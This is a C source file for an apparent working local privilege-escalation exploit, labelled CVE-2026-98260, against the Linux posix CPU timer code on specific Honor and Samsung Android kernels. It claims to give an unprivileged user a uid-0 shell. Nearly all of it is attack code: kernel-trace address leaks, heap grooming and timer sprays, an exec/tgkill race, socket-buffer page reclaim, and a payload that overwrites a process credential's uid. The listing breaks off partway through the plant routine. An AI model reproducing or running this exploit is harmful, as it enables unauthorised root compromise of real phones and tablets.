/*
 * CVE-2026-98260 - posix cpu timers: unprivileged uid-0 shell
 * Target : Honor MagicPad3 Pro 13.3 YLP-W00 / MagicOS 10.0.0,
 *          11.0.0.109 or 11.0.0.117(SP4)
 * Kernel : 6.12.38-android16-5-gfde7767f6ef6-abogki481467632-4k (verified)
 *          6.12.58-android16-6-g3a7ac1674240-abogki541502914-4k (verified)
 *          6.12.58-android16-6-g142ddad31e60-abogki576095858-4k (static, 117)
 *          6.1.162-android14-11 / SM-A556E A556EXXUIEZJ1 (static, pending)
 * SELinux: Enforcing
 * Patches: absent
 * Mitig. : KASLR=on SMEP=on SMAP=on PAN=on; KASAN compiled but disabled
 * Status : EXP(root shell) - shell executes as uid 0 under SELinux
 *
 * Instead of pointing the task at a fake cred (exp.c), this stage modifies a
 * real cred in place.  A child execs this binary; the exec allocates a private
 * cred (cred_jar) which is leaked from the kmem trace.  The 6.12 profiles
 * match the prepare_creds call-site low21; the 6.1 profile leaves it zero and
 * matches the cache's bytes_req/bytes_alloc instead.  The child blocks on a
 * pipe while the stale timer node is reaped against a payload whose single
 * rb_erase writes
 *
 *     [cred + cred_uid_off] = 0   (uid/gid of the exec'd child)
 *
 * cred_uid_off is 8 on 6.12 (8-byte usage) and 4 on 6.1 (4-byte usage).
 *
 * With cred->uid now 0, the child calls setuid(0): the kernel accepts it
 * without CAP_SETUID because kuid == old->uid, and sets euid/fsuid to 0.
 * cred == real_cred stays true, the SELinux blob stays valid, and execve of
 * /system/bin/sh copies the cred through the normal commit_creds path.
 *
 * The resulting task is uid 0 inside u:r:shell:s0 with the exec capability
 * fixup (bounding set only), so it owns root files by DAC but has no
 * CAP_DAC_OVERRIDE; it is not unrestricted system root.
 *
 * Default action prints id and the context; pass "shell" for an interactive
 * shell.  On any unverified state the process parks without reaping.  A
 * failed plant leaves a zombie behind; a keeper parent (lifecycle.h) and a
 * separate session keep it alive, and a closed stdout pipe cannot kill it.
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdarg.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <errno.h>
#include <fcntl.h>
#include <poll.h>
#include <sched.h>
#include <signal.h>
#include <stdint.h>
#include <stdatomic.h>
#include <time.h>
#include <pthread.h>
#include <sys/mman.h>
#include <sys/socket.h>
#include <sys/syscall.h>
#include <sys/wait.h>
#include <sys/ptrace.h>
#include <sys/prctl.h>
#include <sys/stat.h>

#include "vuln_precheck.h"
#include "trace_ids.h"
#include "lifecycle.h"

#define TR "/sys/kernel/tracing"
#define CPU_TRIG 2
#define NTIMERS 4096
#define VICTIM_IDX 2048
#define PREFILL_TIMERS 4096
#define VMA_COUNT 50000
#define HELPER_STACK (1 << 20)
#define LOCKERS 3
#define PAGE 4096UL
#define SOCKBUF 8192
#define MAX_SOCKS 1024

#define STATIC_TIMER_SITE (cve98260_active_profile->timer_site)
#define TIMER_SITE_LOW21  (cve98260_active_profile->timer_low21)
#define TIMER_ALLOC       (cve98260_active_profile->timer_alloc)

/*
 * The live call-site address of the k_itimer allocation, discovered during
 * calibration.  The image link address and the running kernel can differ by
 * a build/section shift that is not a multiple of 2 MiB, so filtering on the
 * static low 21 bits is not portable.  The full live address is stable for
 * the whole boot; slide = live - STATIC_TIMER_SITE then shifts every profile
 * symbol by the same amount.
 */
static unsigned long long g_timer_site;
static unsigned long long g_cred_site;

#define CRED_SITE_LOW21 (cve98260_active_profile->cred_low21)
#define CRED_REQ        (cve98260_active_profile->cred_req)
#define CRED_ALLOC      (cve98260_active_profile->cred_alloc)
#define CRED_UID_OFF    (cve98260_active_profile->cred_uid_off)
/* struct cred: uid,gid,suid,sgid,euid,egid - euid is 0x10 past uid. */
#define CRED_EUID_OFF   (CRED_UID_OFF + 0x10)

/*
 * Diagnostic-only target: a world-readable sysctl in .data.  Zeroing it is
 * harmless and immediately observable from the shell, which separates a
 * broken reclaim/erase from a wrong cred address.
 */
#define PERF_PARANOID_STATIC 0xffffffc00a2cb3bcULL

#define CHILD_HELLO 0x52445931
#define CHILD_MAGIC 0x50474552

struct ev {
    unsigned type;
    int pid;
    unsigned long long site, ptr, req, alloc;
    unsigned long long pfn;
    unsigned order;
    unsigned long long gfp;
    unsigned long long tstamp;
};

struct child_report {
    int magic;
    int uid, euid;
    int setuid_ret, setuid_errno;
    int ruid, reuid, rsuid;
};

static _Atomic int g_go, g_stop, g_locker_started, g_locker_cpu;
static _Atomic int g_exec_tid, g_target_tgid;
static void *g_frag_base;
static size_t g_frag_len;
static unsigned long long g_slide;
static int g_ready_w = -1, g_ack_r = -1, g_tid_w = -1;
static int g_timer_go_r = -1, g_timer_go_w = -1;
static int g_cpu = CPU_TRIG;
static unsigned long long g_base;
static int g_held;

static void logf(const char *fmt, ...)
{
    va_list ap, ap2;

    va_start(ap, fmt);
    vprintf(fmt, ap);
    if (cve_lifecycle_log_fd >= 0) {
        va_copy(ap2, ap);
        vdprintf(cve_lifecycle_log_fd, fmt, ap2);
        va_end(ap2);
    }
    va_end(ap);
    (void)fsync(STDOUT_FILENO);
    if (cve_lifecycle_log_fd >= 0)
        (void)fsync(cve_lifecycle_log_fd);
}

static int wr(const char *p, const char *s)
{
    int fd = open(p, O_WRONLY);
    if (fd < 0) return -1;
    int r = write(fd, s, strlen(s));
    close(fd);
    return r < 0 ? -1 : 0;
}
static void pin(int cpu)
{
    cpu_set_t set; CPU_ZERO(&set); CPU_SET(cpu, &set);
    sched_setaffinity(0, sizeof(set), &set);
}
static unsigned u32(const unsigned char *b, size_t o){unsigned v;memcpy(&v,b+o,4);return v;}
static unsigned long long u64(const unsigned char *b, size_t o){unsigned long long v;memcpy(&v,b+o,8);return v;}

static void enable_events(void)
{
    static const char *evs[] = {
        "enable_event:kmem:kmem_cache_alloc\n",
        "enable_event:kmem:mm_page_free\n",
        "enable_event:kmem:mm_page_alloc\n",
    };
    for (unsigned i = 0; i < sizeof(evs)/sizeof(evs[0]); i++)
        wr(TR "/events/kmem/rss_stat/trigger", evs[i]);
}

static void drain_cpu(int cpu)
{
    unsigned char tmp[65536];
    char path[128];
    snprintf(path, sizeof(path), TR "/per_cpu/cpu%d/trace_pipe_raw", cpu);
    int fd = open(path, O_RDONLY | O_NONBLOCK);
    if (fd < 0) return;
    while (read(fd, tmp, sizeof(tmp)) > 0)
        ;
    close(fd);
}
static void trace_start(void)
{
    wr(TR "/tracing_on", "0");
    wr(TR "/trace", "\n");
    drain_cpu(g_cpu);
    wr(TR "/tracing_on", "1");
}
static void trace_stop(void) { wr(TR "/tracing_on", "0"); }

static long read_cpu(int cpu, unsigned char *buf, size_t cap)
{
    char path[128]; size_t tot = 0;
    snprintf(path, sizeof(path), TR "/per_cpu/cpu%d/trace_pipe_raw", cpu);
    int fd = open(path, O_RDONLY | O_NONBLOCK);
    if (fd < 0) return -1;
    while (tot < cap) {
        ssize_t r = read(fd, buf + tot, cap - tot);
        if (r <= 0) break;
        tot += (size_t)r;
    }
    close(fd);
    return (long)tot;
}

static int parse_events(const unsigned char *b, size_t n, struct ev *out, int max)
{
    int cnt = 0;
    for (size_t base = 0; base + PAGE <= n; base += PAGE) {
        unsigned long long commit = u64(b, base + 8);
        unsigned long long ts = u64(b, base);
        size_t o = base + 16, end = base + 16 + commit;
        if (end > base + PAGE) end = base + PAGE;
        while (o + 4 <= end) {
            unsigned hdr = u32(b, o), tl = hdr & 31, td = hdr >> 5;
            size_t total; int data = 0;
            if (tl == 29) {
                if (!td) break;
                total = 4 + u32(b, o + 4);
                ts += ((unsigned long long)u32(b, o + 4) << 27) | td;
            } else if (tl == 30) {
                total = 8;
                ts = ((unsigned long long)u32(b, o + 4) << 27) | td;
            } else if (tl == 31) {
                total = 8;
            } else if (tl == 0) {
                total = 4 + u32(b, o + 4);
                data = 1;
                ts += td;
            } else {
                total = 4 + tl * 4;
                data = 1;
                ts += td;
            }
            size_t p = o + (tl == 0 ? 8 : 4);
            if (data && total >= 28 && p + 28 <= end && cnt < max) {
                unsigned type = u32(b, p) & 0xffff;
                if (type == EV_KMEM_CACHE_ALLOC || type == EV_KMALLOC) {
                    struct ev *e = &out[cnt++];
                    e->type = type;
                    e->tstamp = ts;
                    memcpy(&e->pid, b + p + 4, 4);
                    e->site = u64(b, p + 8);
                    e->ptr = u64(b, p + 16);
                    e->req = u64(b, p + 24);
                    e->alloc = u64(b, p + 32);
                } else if (type == EV_MM_PAGE_FREE || type == EV_MM_PAGE_ALLOC) {
                    struct ev *e = &out[cnt++];
                    e->type = type;
                    e->tstamp = ts;
                    memcpy(&e->pid, b + p + 4, 4);
                    e->pfn = u64(b, p + 8);
                    e->order = u32(b, p + 16);
                    e->gfp = u64(b, p + 24);
                }
            }
            if (total < 4) break;
            o += total;
        }
    }
    return cnt;
}

static int ev_is_timer_alloc(const struct ev *e, int pid)
{
    if (e->type != EV_KMEM_CACHE_ALLOC)
        return 0;
    if (pid >= 0 && e->pid != pid)
        return 0;
    if (e->req != TIMER_ALLOC || e->alloc != TIMER_ALLOC)
        return 0;
    if (g_timer_site)
        return e->site == g_timer_site;
    return (e->site & 0x1fffff) == TIMER_SITE_LOW21;
}

static unsigned long long calibrate_base(unsigned char *raw, struct ev *evs)
{
    unsigned long long hist[64] = {0}; int hcnt[64] = {0}; int hc = 0;
    unsigned long long recent[32] = {0}; int rn = 0;
    unsigned long long timer_site = 0;
    int me = getpid();
    int made = 0;
    trace_start();
    for (int i = 0; i < 512; i++) {
        struct sigevent ev; timer_t t;
        memset(&ev, 0, sizeof(ev)); ev.sigev_notify = SIGEV_NONE;
        if (timer_create(CLOCK_MONOTONIC, &ev, &t))
            break;
        made++;
    }
    usleep(3000);
    trace_stop();
    long n = read_cpu(g_cpu, raw, 32u << 20);
    int c = n > 0 ? parse_events(raw, (size_t)n, evs, 300000) : 0;
    /*
     * Learn the live timer allocation call-site from this batch of 512
     * timers.  Only records matching the profile's timer cache size and our
     * pid are considered; the dominant site wins.
     */
    {
        unsigned long long cand[64]; int cc[64], nc = 0, best = -1;

        for (int i = 0; i < c; i++) {
            int k, f = 0;

            if (evs[i].type != EV_KMEM_CACHE_ALLOC || evs[i].pid != me ||
                evs[i].req != TIMER_ALLOC || evs[i].alloc != TIMER_ALLOC)
                continue;
            for (k = 0; k < nc; k++)
                if (cand[k] == evs[i].site) { cc[k]++; f = 1; break; }
            if (!f && nc < 64) { cand[nc] = evs[i].site; cc[nc] = 1; nc++; }
        }
        for (int k = 0; k < nc; k++)
            if (best < 0 || cc[k] > cc[best]) best = k;
        if (best >= 0 && cc[best] >= 64) {
            g_timer_site = cand[best];
            logf("[base] live timer_site=%#llx records=%d\n",
                   g_timer_site, cc[best]);
        }
    }
    for (int i = 0; i < c; i++) {
        if (evs[i].type == EV_MM_PAGE_ALLOC && evs[i].order == 1) {
            if (rn < 32) recent[rn++] = evs[i].pfn;
            else {
                memmove(recent, recent + 1, 31 * sizeof(recent[0]));
                recent[31] = evs[i].pfn;
            }
        } else if (ev_is_timer_alloc(&evs[i], me) && rn) {
            unsigned long long slab = evs[i].ptr & ~0x1fffULL;

            if (!timer_site)
                timer_site = evs[i].site;
            for (int j = 0; j < rn; j++) {
                unsigned long long b = slab - (recent[j] << 12);
                int f = 0;
                for (int k = 0; k < hc; k++)
                    if (hist[k] == b) { hcnt[k]++; f = 1; break; }
                if (!f && hc < 64) { hist[hc] = b; hcnt[hc] = 1; hc++; }
            }
        }
    }
    unsigned long long best = 0; int bestc = 0;
    for (int k = 0; k < hc; k++)
        if (hcnt[k] > bestc) { bestc = hcnt[k]; best = hist[k]; }
    logf("[base] made=%d best=%#llx count=%d\n", made, best, bestc);
    if (timer_site) {
        g_slide = timer_site - STATIC_TIMER_SITE;
        logf("[base] timer_site=%#llx slide=%#llx\n", timer_site, g_slide);
    }
    return bestc >= 4 ? best : 0;
}

static void kick_rss(void)
{
    size_t n = (size_t)32 << 20;
    char *p = mmap(NULL, n, PROT_READ | PROT_WRITE,
                   MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);

    if (p == MAP_FAILED)
        return;
    for (size_t i = 0; i < n; i += PAGE)
        p[i] = 1;
    munmap(p, n);
}

static timer_t *g_prefill;
static int g_prefill_n;

static void prefill_timers(int n)
{
    struct sigevent ev;

    g_prefill = calloc((size_t)n, sizeof(*g_prefill));
    if (!g_prefill)
        return;
    memset(&ev, 0, sizeof(ev));
    ev.sigev_notify = SIGEV_NONE;
    for (int i = 0; i < n; i++) {
        if (timer_create(CLOCK_MONOTONIC, &ev, &g_prefill[i]))
            break;
    }
    g_prefill_n = n;
}

static int prepare_fragmented_range(void)
{
    size_t len = (size_t)VMA_COUNT * PAGE;
    int fd = (int)syscall(SYS_memfd_create, "vma-page", 1);
    void *base;
    if (fd < 0 || ftruncate(fd, PAGE)) return -1;
    base = mmap(NULL, len, PROT_NONE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (base == MAP_FAILED) return -1;
    for (unsigned long i = 0; i < VMA_COUNT; i++) {
        void *want = (char *)base + i * PAGE;
        if (mmap(want, PAGE, PROT_READ, MAP_SHARED | MAP_FIXED, fd, 0) != want)
            return -1;
    }
    close(fd);
    g_frag_base = base; g_frag_len = len;
    return 0;
}

static int locker_fn(void *x)
{
    int prot = PROT_NONE;
    unsigned slot = (unsigned)atomic_fetch_add(&g_locker_cpu, 1);
    (void)x;
    pin(slot ? 3 : 1);
    while (!atomic_load(&g_go)) sched_yield();
    atomic_fetch_add(&g_locker_started, 1);
    while (!atomic_load(&g_stop)) {
        syscall(SYS_mprotect, g_frag_base, g_frag_len, prot);
        prot = prot == PROT_NONE ? PROT_READ : PROT_NONE;
    }
    _exit(0);
}
static int killer_fn(void *x)
{
    int tid, tgid;
    (void)x;
    pin(2);
    while (!(tid = atomic_load(&g_exec_tid))) sched_yield();
    tgid = atomic_load(&g_target_tgid);
    for (;;) {
        long r = syscall(SYS_tgkill, tgid, tid, 0);
        if (r < 0 && errno == ESRCH) break;
        sched_yield();
    }
    syscall(SYS_tgkill, tgid, tgid, SIGKILL);
    atomic_store(&g_stop, 1);
    _exit(0);
}
static int spawn_vm_helper(int (*fn)(void *))
{
    void *st = mmap(NULL, HELPER_STACK, PROT_READ | PROT_WRITE,
                    MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (st == MAP_FAILED) return -1;
    int p = clone(fn, (char *)st + HELPER_STACK, CLONE_VM | SIGCHLD, NULL);
    if (p < 0) munmap(st, HELPER_STACK);
    return p;
}

static void *exec_thread(void *x)
{
    struct sigevent ev_none, ev_victim;
    struct itimerspec dormant;
    char b = 'R', ack;
    char *const argv[] = { (char *)"", NULL };
    char *const envp[] = { NULL };
    (void)x;
    pin(2);
    prctl(PR_SET_NAME, "yexec", 0, 0, 0);
    memset(&ev_none, 0, sizeof(ev_none));
    ev_none.sigev_notify = SIGEV_NONE;
    memset(&ev_victim, 0, sizeof(ev_victim));
    ev_victim.sigev_notify = SIGEV_SIGNAL;
    ev_victim.sigev_signo = SIGRTMIN;
    memset(&dormant, 0, sizeof(dormant));
    dormant.it_value.tv_sec = 3600;

    if (write(g_ready_w, &b, 1) != 1) _exit(117);
    if (read(g_ack_r, &ack, 1) != 1) _exit(118);

    for (int i = 0; i < NTIMERS; i++) {
        timer_t t;
        struct sigevent *e = (i == VICTIM_IDX) ? &ev_victim : &ev_none;
        if (timer_create(CLOCK_THREAD_CPUTIME_ID, e, &t)) _exit(120);
        if (i == VICTIM_IDX && timer_settime(t, 0, &dormant, NULL)) _exit(121);
    }
    {
        int tid = (int)syscall(SYS_gettid);
        atomic_store(&g_exec_tid, tid);
        if (write(g_tid_w, &tid, sizeof(tid)) != sizeof(tid)) _exit(122);
    }
    /*
     * Stay paused until the parent has captured V, built the payload and
     * armed the spray.  If the exec runs first the timers are freed before
     * any spray page exists and the stale node is reaped against memory we
     * never controlled.
     */
    if (g_timer_go_r >= 0) {
        char tgo;

        if (read(g_timer_go_r, &tgo, 1) != 1) _exit(124);
        close(g_timer_go_r);
        g_timer_go_r = -1;
    }
    atomic_store(&g_go, 1);
    while (atomic_load(&g_locker_started) < LOCKERS) sched_yield();
    for (volatile unsigned long i = 0; i < 5000000UL; i++)
        __asm__ volatile("" ::: "memory");
    execve("/proc/self/exe", argv, envp);
    _exit(123);
}

static void run_target(void)
{
    pthread_t th;
    sigset_t set;
    atomic_store(&g_target_tgid, (int)getpid());
    pin(2);
    if (prepare_fragmented_range()) _exit(110);
    for (int i = 0; i < LOCKERS; i++)
        if (spawn_vm_helper(locker_fn) < 0) _exit(111);
    if (spawn_vm_helper(killer_fn) < 0) _exit(112);
    sigemptyset(&set); sigaddset(&set, SIGRTMIN);
    pthread_sigmask(SIG_BLOCK, &set, NULL);
    if (pthread_create(&th, NULL, exec_thread, NULL)) _exit(114);
    for (;;) sched_yield();
}

static int wait_zombie(pid_t pid, siginfo_t *si)
{
    struct timespec pause = { .tv_nsec = 10000000 };
    for (int i = 0; i < 400; i++) {
        memset(si, 0, sizeof(*si));
        if (waitid(P_PID, (id_t)pid, si, WEXITED | WNOHANG | WNOWAIT))
            return -1;
        if (si->si_pid == pid) return 0;
        nanosleep(&pause, NULL);
    }
    return -1;
}

static long now_ms(void)
{
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (long)ts.tv_sec * 1000 + ts.tv_nsec / 1000000;
}

static void park_forever(const char *why)
{
    logf("PARKED=1\n");
    logf("[!] %s -- parking without reap (zombie held)\n", why);
    fflush(stdout);
    for (;;)
        pause();
}

static void build_zero(unsigned char *buf, size_t off, unsigned long long S)
{
    memset(buf, 0, SOCKBUF);
    *(unsigned long long *)(buf + off + 0x10) = S;
}

#define SPRAY_THREADS 8
#define SPRAY_SOCKS 2048
#define SPRAY_PRE 2000
#define SPRAY_POST 10000
static _Atomic int g_burst, g_burst2, g_stop_spray;
static _Atomic int g_spray_tids[SPRAY_THREADS];
static int g_pool[SPRAY_SOCKS][2];
static int g_pool_n;
static int g_rawfd[8] = { -1, -1, -1, -1, -1, -1, -1, -1 };

struct spray_arg {
    unsigned char *payload;
    int sock_first, sock_count, cpu, idx;
};

static void ensure_pool(void)
{
    int snd = 16 << 20;

    if (g_pool_n)
        return;
    for (int i = 0; i < SPRAY_SOCKS; i++) {
        if (socketpair(AF_UNIX, SOCK_STREAM, 0, g_pool[i]))
            break;
        setsockopt(g_pool[i][0], SOL_SOCKET, SO_SNDBUF, &snd, sizeof(snd));
        setsockopt(g_pool[i][1], SOL_SOCKET, SO_RCVBUF, &snd, sizeof(snd));
        g_pool_n++;
    }
    if (!g_pool_n)
        park_forever("no spray sockets");
}

static void reset_pool(void)
{
    for (int i = 0; i < g_pool_n; i++) {
        close(g_pool[i][0]);
        close(g_pool[i][1]);
        g_pool[i][0] = g_pool[i][1] = -1;
    }
    g_pool_n = 0;
}

static void ensure_raw(void)
{
    for (int cpu = 0; cpu < 8; cpu++) {
        char path[128];

        if (g_rawfd[cpu] >= 0)
            continue;
        snprintf(path, sizeof(path), TR "/per_cpu/cpu%d/trace_pipe_raw", cpu);
        g_rawfd[cpu] = open(path, O_RDONLY | O_NONBLOCK);
    }
}

static long read_fd(int fd, unsigned char *buf, size_t cap)
{
    size_t tot = 0;

    if (fd < 0)
        return 0;
    while (tot < cap) {
        ssize_t r = read(fd, buf + tot, cap - tot);

        if (r <= 0)
            break;
        tot += (size_t)r;
    }
    return (long)tot;
}

/*
 * Non-destructive page-lifetime diagnostic.
 *
 * Allocate a full posix_timers_cache slab with ordinary CLOCK_MONOTONIC
 * timers, delete them (no exec failure, no stale timer), then watch the
 * freed order-1 slab pfn for 60 s.  This classifies whether an order-2
 * allocation that steals the page is short-lived or long-lived.
 */
static int page_lifetime_test(unsigned char *raw, struct ev *evs)
{
    timer_t *timers = calloc(PREFILL_TIMERS, sizeof(*timers));
    unsigned long long *ptrs = calloc(PREFILL_TIMERS, sizeof(*ptrs));
    struct sigevent sev;
    int nt = 0, np = 0;
    unsigned long long V = 0, target_pfn, slab_pfn;
    long n;
    int c;

    if (!timers || !ptrs)
        return 1;
    memset(&sev, 0, sizeof(sev));
    sev.sigev_notify = SIGEV_NONE;
    trace_start();
    for (; nt < PREFILL_TIMERS; nt++)
        if (timer_create(CLOCK_MONOTONIC, &sev, &timers[nt]))
            break;
    usleep(20000);
    trace_stop();
    n = read_cpu(g_cpu, raw, 48u << 20);
    c = n > 0 ? parse_events(raw, (size_t)n, evs, 400000) : 0;
    for (int i = 0; i < c && np < PREFILL_TIMERS; i++)
        if (ev_is_timer_alloc(&evs[i], (int)getpid()))
            ptrs[np++] = evs[i].ptr;
    for (int i = 0; i < np && !V; i++) {
        unsigned long long slab = ptrs[i] & ~0x1fffULL;
        int own = 0;

        for (int j = 0; j < np; j++)
            if ((ptrs[j] & ~0x1fffULL) == slab)
                own++;
        if (own == 32)
            V = ptrs[i];
    }
    if (!V) {
        logf("[-] pagelifetime: no full slab (timers=%d recs=%d)\n", nt, np);
        for (int i = 0; i < nt; i++)
            timer_delete(timers[i]);
        free(timers); free(ptrs);
        return 1;
    }
    target_pfn = (V - g_base) >> 12;
    slab_pfn = target_pfn & ~1ULL;
    logf("[page] V=%#llx pfn=%#llx slab=%#llx timers=%d recs=%d\n",
           V, target_pfn, slab_pfn, nt, np);

    ensure_raw();
    trace_start();
    for (int i = 0; i < nt; i++)
        timer_delete(timers[i]);
    free(timers); free(ptrs);

    long t0 = now_ms();
    int freed = 0;
    unsigned long long free_ts = 0, alloc_ts = 0, next_free_ts = 0;
    int free_cpu = -1;
    while (!freed && now_ms() - t0 < 60000) {
        for (int cpu = 0; cpu < 8 && !freed; cpu++) {
            long m = read_fd(g_rawfd[cpu], raw, 32u << 20);
            int k = m > 0 ? parse_events(raw, (size_t)m, evs, 400000) : 0;

            for (int j = 0; j < k; j++)
                if (evs[j].type == EV_MM_PAGE_FREE && evs[j].order == 1 &&
                    evs[j].pfn == slab_pfn) {
                    freed = 1;
                    free_ts = evs[j].tstamp;
                    free_cpu = cpu;
                    break;
                }
        }
        if (!freed)
            usleep(1000);
    }
    logf("[page] freed=%d after %ldms free_ts=%llu cpu=%d\n",
           freed, now_ms() - t0, free_ts, free_cpu);
    if (!freed) {
        trace_stop();
        return 1;
    }

    /*
     * A movable anonymous fault is the direct pageblock-type probe: if the
     * freed slab page is in a MOVABLE pageblock, this large fault stream
     * should eventually allocate the target pfn (possibly order-0).
     */
    {
        size_t alen = 256UL << 20;
        unsigned char *ap = mmap(NULL, alen, PROT_READ | PROT_WRITE,
                                 MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);

        if (ap != MAP_FAILED) {
            logf("[page] anon_touch len=%zu\n", alen);
            for (size_t i = 0; i < alen; i += PAGE)
                ap[i] = 1;
        }
    }
    /*
     * Reclaimable-slab probe: dentry/inode objects are charged to
     * SLAB_RECLAIM_ACCOUNT, so their slab pages come from RECLAIMABLE
     * pageblocks.  If the target page lives in such a pageblock, this file
     * storm should be able to allocate it.
     */
    {
        int made = 0, fd;
        char path[128];

        (void)mkdir("/data/local/tmp/cve98260", 0700);
        (void)mkdir("/data/local/tmp/cve98260/pgspray", 0700);
        for (int i = 0; i < 20000; i++) {
            snprintf(path, sizeof(path), "/data/local/tmp/cve98260/pgspray/f%05d", i);
            fd = open(path, O_CREAT | O_RDWR, 0600);
            if (fd < 0)
                break;
            close(fd);
            made++;
        }
        logf("[page] dentry_spray files=%d\n", made);
    }
    t0 = now_ms();
    while (now_ms() - t0 < 60000) {
        for (int cpu = 0; cpu < 8; cpu++) {
            long m = read_fd(g_rawfd[cpu], raw, 32u << 20);
            int k = m > 0 ? parse_events(raw, (size_t)m, evs, 400000) : 0;

            for (int j = 0; j < k; j++) {
                if (evs[j].type == EV_MM_PAGE_ALLOC &&
                    (evs[j].pfn == slab_pfn || evs[j].pfn == target_pfn)) {
                    if (!alloc_ts) {
                        alloc_ts = evs[j].tstamp;
                        logf("[page] alloc order=%u pfn=%#llx gfp=%#llx "
                               "dt_ns=%lld cpu=%d\n",
                               evs[j].order, evs[j].pfn, evs[j].gfp,
                               (long long)(alloc_ts - free_ts), cpu);
                    }
                } else if (evs[j].type == EV_MM_PAGE_FREE &&
                           (evs[j].pfn == slab_pfn ||
                            evs[j].pfn == target_pfn)) {
                    if (!next_free_ts) {
                        next_free_ts = evs[j].tstamp;
                        logf("[page] next_free order=%u pfn=%#llx "
                               "dt_alloc_ns=%lld cpu=%d\n",
                               evs[j].order, evs[j].pfn,
                               (long long)(next_free_ts - alloc_ts), cpu);
                    }
                }
            }
        }
        usleep(1000);
    }
    logf("[page] done alloc=%llu next_free=%llu\n",
           alloc_ts, next_free_ts);
    trace_stop();
    return 0;
}

static void *spray_thread(void *x)
{
    struct spray_arg *a = x;
    int w = 0;

    atomic_store(&g_spray_tids[a->idx], (int)syscall(SYS_gettid));
    pin(a->cpu);
    while (!atomic_load(&g_burst)) {
        if (atomic_load(&g_stop_spray))
            return NULL;
        sched_yield();
    }
    /* Phase 1 runs before the target execs; it catches an early free. */
    while (!atomic_load(&g_stop_spray) && w < SPRAY_PRE) {
        int k = a->sock_first + (w % a->sock_count);

        (void)write(g_pool[k][0], a->payload, SOCKBUF);
        w++;
    }
    /* Phase 2 is released when the parent sees the victim page free. */
    while (!atomic_load(&g_burst2) && !atomic_load(&g_stop_spray))
        sched_yield();
    while (!atomic_load(&g_stop_spray) && w < SPRAY_PRE + SPRAY_POST) {
        int k = a->sock_first + (w % a->sock_count);

        (void)write(g_pool[k][0], a->payload, SOCKBUF);
        w++;
    }
    return NULL;
}

struct plant_res { unsigned long long V, A, slab_pfn; int ok; };

/*
 * The target page is only reclaimed by us if one of the spray threads made
 * the order-1 allocation.  Checking pfn/order alone can match an unrelated
 * allocation, after which the reap erases a node we never controlled.
 */
static int ev_page_alloc_ours(const struct ev *e, unsigned long long pfn)
{
    if (e->type != EV_MM_PAGE_ALLOC || e->order != 1 || e->pfn != pfn)
        return 0;
    for (int i = 0; i < SPRAY_THREADS; i++)
        if (e->pid == atomic_load(&g_spray_tids[i]))
            return 1;
    return 0;
}

static void proc_comm(pid_t pid, char *buf, size_t n);

static void run_plant(unsigned long long target, int tag,
                      struct plant_res *res, unsigned char *raw, struct ev *evs)
{
    int ready_p[2], ack_p[2], tid_p[2], tgo_p[2];
    pthread_t th[SPRAY_THREADS];
    struct spray_arg args[SPRAY_THREADS];
    unsigned char *payload = NULL;
    unsigned long long V = 0, site0 = 0;
    unsigned long long slab_pfn = 0;
    int etid = 0, nrec = 0, per, hit = 0, free_seen = 0, started = 0;

    memset(res, 0, sizeof(*res));
    if (pipe(ready_p) || pipe(ack_p) || pipe(tid_p) || pipe(tgo_p)) {
        logf("[-] plant%d pipe failed\n", tag);
        return;
    }
    pid_t T = fork();
    if (T < 0) {
        logf("[-] plant%d fork failed\n", tag);
        return;
    }
    if (T == 0) {
        close(ready_p[0]); close(ack_p[1]); close(tid_p[0]); close(tgo_p[1]);
        g_ready_w = ready_p[1]; g_ack_r = ack_p[0]; g_tid_w = tid_p[1];
        g_timer_go_r = tgo_p[0];
        run_target();
        _exit(115);
    }
    close(ready_p[1]); close(ack_p[0]); close(tid_p[1]); close(tgo_p[0]);
    g_timer_go_w = tgo_p[1];
    char ch;
    if (read(ready_p[0], &ch, 1) != 1) {
        logf("[-] plant%d trigger never ready\n", tag);
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        if (g_timer_go_w >= 0) { close(g_timer_go_w); g_timer_go_w = -1; }
        return;
    }
    trace_start();
    if (write(ack_p[1], "A", 1) != 1)
        logf("[-] ack failed\n");
    if (read(tid_p[0], &etid, sizeof(etid)) != sizeof(etid))
        logf("[-] exec tid not received\n");
    close(ready_p[0]); close(ack_p[1]); close(tid_p[0]);

    /*
     * The exec thread is paused after creating its 4096 timers and the
     * victim is still queued.  Capture V and its slab pfn now, before the
     * exec frees them, and build the fake node while the page is still the
     * timer slab.
     */
    long n = read_cpu(g_cpu, raw, 48u << 20);
    int c = n > 0 ? parse_events(raw, (size_t)n, evs, 400000) : 0;

    for (int i = 0; i < c; i++) {
        if (ev_is_timer_alloc(&evs[i], etid)) {
            if (nrec == 0) site0 = evs[i].site;
            if (nrec == VICTIM_IDX) V = evs[i].ptr;
            nrec++;
        }
    }
    if (!V || !site0) {
        trace_stop();
        logf("[-] plant%d victim not captured (recs=%d); holding child\n",
             tag, nrec);
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        if (g_timer_go_w >= 0) { close(g_timer_go_w); g_timer_go_w = -1; }
        g_held++;
        return;
    }
    unsigned long long slide = site0 - STATIC_TIMER_SITE;
    unsigned long long pfn = (V - g_base) >> 12;
    slab_pfn = pfn & ~1ULL;
    unsigned long long vslab = V & ~0x1fffULL;
    int slab_own = 0;
    for (int i = 0; i < c; i++)
        if (ev_is_timer_alloc(&evs[i], etid) &&
            (evs[i].ptr & ~0x1fffULL) == vslab)
            slab_own++;
    int slab_need = (int)(0x2000 / TIMER_ALLOC);

    logf("[+] plant%d V=%#llx A=%#llx pfn=%#llx slab=%#llx slide=%#llx "
         "recs=%d slab_own=%d/%d\n",
         tag, V, V + 0x78, pfn, slab_pfn, slide, nrec, slab_own, slab_need);
    /*
     * A single foreign k_itimer in the victim's 8 KiB slab keeps the page
     * off the buddy list forever, so the burst can never reclaim it.  Draw
     * again instead of racing a page that cannot free.
     */
    if (slab_own < slab_need) {
        trace_stop();
        logf("[-] plant%d victim slab shared (%d/%d own); retryable\n",
             tag, slab_own, slab_need);
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        if (g_timer_go_w >= 0) { close(g_timer_go_w); g_timer_go_w = -1; }
        return;
    }

    size_t off = (size_t)((V & 0x1fff) + 0x78);
